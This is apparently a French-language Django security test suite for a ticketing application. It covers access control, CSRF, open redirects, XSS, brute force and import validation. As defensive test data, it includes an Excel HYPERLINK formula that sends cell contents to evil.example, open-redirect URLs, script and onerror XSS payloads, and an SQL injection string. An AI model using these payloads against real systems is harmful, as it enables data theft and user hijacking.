"""Tests de sécurité : contrôle d'accès, CSRF, XSS, redirection ouverte, injection de formule Excel,
force brute sur la connexion, en-têtes HTTP, entrées hostiles au scan et à l'import."""
from io import BytesIO
from unittest import mock

from django.test import Client, TestCase, override_settings
from django.urls import reverse
from openpyxl import load_workbook

from billetterie.models import Journal, Participant
from billetterie.services import excel
from billetterie.tests.outils import (
    MOT_DE_PASSE,
    creer_controleur,
    creer_gerant,
    creer_roles,
    creer_utilisateur,
    fichier_excel,
)

# Pages du gérant consultables en GET
PAGES_GERANT = [
    "billet", "billet_image", "suivi", "exporter", "importer", "modele_import",
    "envoi", "apercu_mail", "progression_envoi",
]
# Actions du gérant (POST uniquement)
ACTIONS_GERANT = ["envoyer_test", "lancer_envoi", "arreter_envoi", "ajout_manuel"]


class ControleAcces(TestCase):
    def setUp(self):
        creer_roles()
        self.gerant = creer_gerant()
        self.controleur = creer_controleur()
        self.sans_role = creer_utilisateur("intrus")
        self.p = Participant.objects.create(nom="Alice", email="alice@example.com")

    def _urls_gerant(self):
        urls = [reverse(n) for n in PAGES_GERANT + ACTIONS_GERANT]
        urls += [reverse(n, args=[self.p.pk]) for n in ("renvoyer_billet", "suspendre_participant", "redonner_acces")]
        return urls

    def test_anonyme_redirige_vers_connexion_partout(self):
        for url in self._urls_gerant() + [reverse("scan"), reverse("scan_compteur"), reverse("accueil")]:
            with self.subTest(url=url):
                r = self.client.get(url)
                self.assertEqual(r.status_code, 302)
                self.assertTrue(r["Location"].startswith(reverse("login")))
        r = self.client.post(reverse("scan_valider"), {"code": self.p.code})
        self.assertEqual(r.status_code, 302)
        self.p.refresh_from_db()
        self.assertIsNone(self.p.entre_le)

    def test_controleur_refuse_sur_toutes_les_pages_du_gerant(self):
        self.client.force_login(self.controleur)
        for url in self._urls_gerant():
            with self.subTest(url=url):
                self.assertEqual(self.client.get(url).status_code, 403)
                self.assertEqual(self.client.post(url).status_code, 403)

    def test_controleur_n_a_pas_acces_a_l_admin(self):
        self.client.force_login(self.controleur)
        r = self.client.get("/admin/")
        self.assertEqual(r.status_code, 302)
        self.assertIn("/admin/login/", r["Location"])

    def test_compte_sans_role_refuse_partout_meme_au_scan(self):
        self.client.force_login(self.sans_role)
        for url in self._urls_gerant() + [reverse("scan"), reverse("scan_compteur"), reverse("accueil")]:
            with self.subTest(url=url):
                self.assertEqual(self.client.get(url).status_code, 403)
        self.assertEqual(self.client.post(reverse("scan_valider"), {"code": self.p.code}).status_code, 403)

    def test_actions_refusent_get(self):
        self.client.force_login(self.gerant)
        for url in [reverse(n) for n in ACTIONS_GERANT] + [reverse("renvoyer_billet", args=[self.p.pk]),
                                                            reverse("scan_valider")]:
            with self.subTest(url=url):
                self.assertEqual(self.client.get(url).status_code, 405)

    def test_fichiers_importes_jamais_servis(self):
        self.client.force_login(self.gerant)
        self.assertEqual(self.client.get("/media/imports/participants.xlsx").status_code, 404)


class Csrf(TestCase):
    def setUp(self):
        creer_roles()
        self.gerant = creer_gerant()
        self.p = Participant.objects.create(nom="Alice", email="alice@example.com")
        self.client = Client(enforce_csrf_checks=True)
        self.client.force_login(self.gerant)

    def test_post_sans_jeton_refuse(self):
        for url, donnees in [
            (reverse("scan_valider"), {"code": self.p.code}),
            (reverse("lancer_envoi"), {}),
            (reverse("arreter_envoi"), {}),
            (reverse("envoyer_test"), {"adresse": "x@example.com"}),
            (reverse("renvoyer_billet", args=[self.p.pk]), {}),
            (reverse("importer"), {}),
        ]:
            with self.subTest(url=url):
                self.assertEqual(self.client.post(url, donnees).status_code, 403)
        self.p.refresh_from_db()
        self.assertIsNone(self.p.entre_le)


class RedirectionOuverte(TestCase):
    def setUp(self):
        creer_roles()
        self.client.force_login(creer_gerant())
        self.p = Participant.objects.create(nom="Alice", email="alice@example.com")

    def test_suivant_hors_site_ignore(self):
        url = reverse("renvoyer_billet", args=[self.p.pk])
        for suivant in ["//evil.example/", "/\\evil.example/", "https://evil.example/", "/\t/evil.example/",
                        "\\\\evil.example"]:
            with self.subTest(suivant=suivant), mock.patch("billetterie.services.envoi.renvoyer_billet"):
                r = self.client.post(url, {"suivant": suivant})
                self.assertEqual(r.status_code, 302)
                self.assertEqual(r["Location"], reverse("suivi"))

    def test_suivant_interne_conserve(self):
        url = reverse("renvoyer_billet", args=[self.p.pk])
        with mock.patch("billetterie.services.envoi.renvoyer_billet"):
            r = self.client.post(url, {"suivant": "/suivi/?statut=rejete&page=2"})
        self.assertEqual(r["Location"], "/suivi/?statut=rejete&page=2")


class InjectionFormuleExcel(TestCase):
    def test_export_ecrit_les_formules_comme_du_texte(self):
        hostile = '=HYPERLINK("https://evil.example/?d="&B2,"Cliquez")'
        Participant.objects.create(nom=hostile, email="=cmd@example.com")
        Participant.objects.create(nom="+33 Léa", email="lea@example.com")
        classeur = load_workbook(BytesIO(excel.exporter_participants(Participant.objects.order_by("pk"))))
        feuille = classeur.active
        for cellule in (feuille["A2"], feuille["B2"], feuille["A3"]):
            with self.subTest(cellule=cellule.coordinate):
                self.assertNotEqual(cellule.data_type, "f")
        self.assertIn("HYPERLINK", str(feuille["A2"].value))


class Xss(TestCase):
    NOM = '<script>alert("x")</script><img src=x onerror=alert(1)>'

    def setUp(self):
        creer_roles()
        self.client.force_login(creer_gerant())
        self.p = Participant.objects.create(nom=self.NOM, email="xss@example.com")

    def test_nom_echappe_dans_le_suivi(self):
        r = self.client.get(reverse("suivi"))
        self.assertNotContains(r, "<script>alert")
        self.assertNotContains(r, "<img src=x")
        self.assertContains(r, "&lt;script&gt;")

    def test_nom_echappe_dans_l_apercu_du_billet_et_scripts_bloques(self):
        r = self.client.get(reverse("apercu_mail"), {"participant": self.p.pk})
        self.assertNotContains(r, "<script>alert")
        self.assertNotContains(r, "<img src=x")
        self.assertIn("script-src 'none'", r["Content-Security-Policy"])

    def test_nom_echappe_au_scan(self):
        self.client.force_login(creer_controleur())
        r = self.client.post(reverse("scan_valider"), {"code": self.p.code})
        # JSON : affiché par textContent côté navigateur ; le type empêche toute interprétation HTML.
        self.assertEqual(r["Content-Type"], "application/json")


class EnTetes(TestCase):
    def setUp(self):
        creer_roles()
        self.client.force_login(creer_gerant())

    def test_en_tetes_de_securite(self):
        r = self.client.get(reverse("suivi"))
        self.assertEqual(r["X-Frame-Options"], "DENY")
        self.assertEqual(r["X-Content-Type-Options"], "nosniff")
        csp = r["Content-Security-Policy"]
        for directive in ("default-src 'self'", "script-src 'self'", "object-src 'none'",
                          "frame-ancestors 'self'", "form-action 'self'", "base-uri 'self'"):
            self.assertIn(directive, csp)

    def test_page_de_connexion_protegee_aussi(self):
        self.client.logout()
        r = self.client.get(reverse("login"))
        self.assertIn("script-src 'self'", r["Content-Security-Policy"])

    def test_json_non_mis_en_cache(self):
        self.client.force_login(creer_controleur())
        r = self.client.get(reverse("scan_compteur"))
        self.assertIn("no-store", r["Cache-Control"])


class ForceBrute(TestCase):
    def setUp(self):
        creer_roles()
        creer_gerant()
        self.url = reverse("login")

    def _essai(self, mot_de_passe, ip="203.0.113.5", identifiant="gerant"):
        return self.client.post(self.url, {"username": identifiant, "password": mot_de_passe},
                                REMOTE_ADDR=ip)

    def test_compte_bloque_apres_5_echecs(self):
        for _ in range(5):
            self.assertEqual(self._essai("mauvais").status_code, 200)
        r = self._essai(MOT_DE_PASSE)
        self.assertEqual(r.status_code, 200)
        self.assertNotIn("_auth_user_id", self.client.session)
        self.assertContains(r, "Trop de tentatives")
        self.assertEqual(Journal.objects.filter(action=Journal.Action.CONNEXION_ECHEC).count(), 6)

    def test_blocage_limite_a_l_adresse_ip_de_l_attaquant(self):
        for _ in range(5):
            self._essai("mauvais", ip="203.0.113.5")
        r = self._essai(MOT_DE_PASSE, ip="198.51.100.7")
        self.assertEqual(r.status_code, 302)

    def test_ip_bloquee_quel_que_soit_le_compte(self):
        for i in range(20):
            self._essai("mauvais", identifiant=f"compte{i}")
        r = self._essai(MOT_DE_PASSE)
        self.assertNotIn("_auth_user_id", self.client.session)
        self.assertContains(r, "Trop de tentatives")

    def test_deblocage_apres_le_delai(self):
        from datetime import timedelta

        from django.utils import timezone

        for _ in range(5):
            self._essai("mauvais")
        Journal.objects.update(horodatage=timezone.now() - timedelta(minutes=16))
        self.assertEqual(self._essai(MOT_DE_PASSE).status_code, 302)

    def test_admin_protegee_aussi(self):
        for _ in range(5):
            self.client.post("/admin/login/", {"username": "gerant", "password": "mauvais"},
                             REMOTE_ADDR="203.0.113.5")
        self.client.post("/admin/login/", {"username": "gerant", "password": MOT_DE_PASSE},
                         REMOTE_ADDR="203.0.113.5")
        self.assertNotIn("_auth_user_id", self.client.session)

    def test_ip_reelle_lue_derriere_nginx_uniquement(self):
        from billetterie.securite import adresse_client
        from django.test import RequestFactory

        rf = RequestFactory()
        derriere_proxy = rf.get("/", REMOTE_ADDR="127.0.0.1", HTTP_X_FORWARDED_FOR="1.2.3.4, 203.0.113.9")
        self.assertEqual(adresse_client(derriere_proxy), "203.0.113.9")
        en_direct = rf.get("/", REMOTE_ADDR="198.51.100.7", HTTP_X_FORWARDED_FOR="1.2.3.4")
        self.assertEqual(adresse_client(en_direct), "198.51.100.7")


class EntreesHostiles(TestCase):
    def setUp(self):
        creer_roles()
        self.client.force_login(creer_controleur())

    def test_scan_code_geant_ou_injection(self):
        for code in ["A" * 100_000, "' OR 1=1 --", "%", "_" * 16, "\x00", "<script>"]:
            with self.subTest(code=code[:20]):
                r = self.client.post(reverse("scan_valider"), {"code": code})
                self.assertEqual(r.status_code, 200)
                self.assertEqual(r.json()["statut"], "inconnu")

    def test_import_trop_de_lignes_refuse(self):
        self.client.force_login(creer_gerant())
        with mock.patch.object(excel, "LIGNES_MAX", 3):
            f = fichier_excel([(f"P{i}", f"p{i}@example.com") for i in range(5)])
            r = self.client.post(reverse("importer"), {"fichier": f}, follow=True)
        self.assertContains(r, "lignes maximum")
        self.assertEqual(Participant.objects.count(), 0)

    def test_import_faux_xlsx(self):
        from django.core.files.uploadedfile import SimpleUploadedFile

        self.client.force_login(creer_gerant())
        f = SimpleUploadedFile("piege.xlsx", b"<html><script>alert(1)</script></html>")
        r = self.client.post(reverse("importer"), {"fichier": f}, follow=True)
        self.assertContains(r, "Fichier illisible")


@override_settings(DEBUG=False)
class ErreursSansFuite(TestCase):
    def test_404_sans_details_techniques(self):
        r = self.client.get("/n-existe-pas/")
        self.assertEqual(r.status_code, 404)
        self.assertNotContains(r, "urlpatterns", status_code=404)
        self.assertNotContains(r, "Traceback", status_code=404)


class MotsDePasse(TestCase):
    def test_moins_de_12_caracteres_refuse(self):
        from django.contrib.auth.password_validation import validate_password
        from django.core.exceptions import ValidationError

        with self.assertRaises(ValidationError):
            validate_password("Kq7#vLp2x!")  # 10 caractères
        validate_password("Kq7#vLp2x!Rt9w")  # 14 caractères : accepté
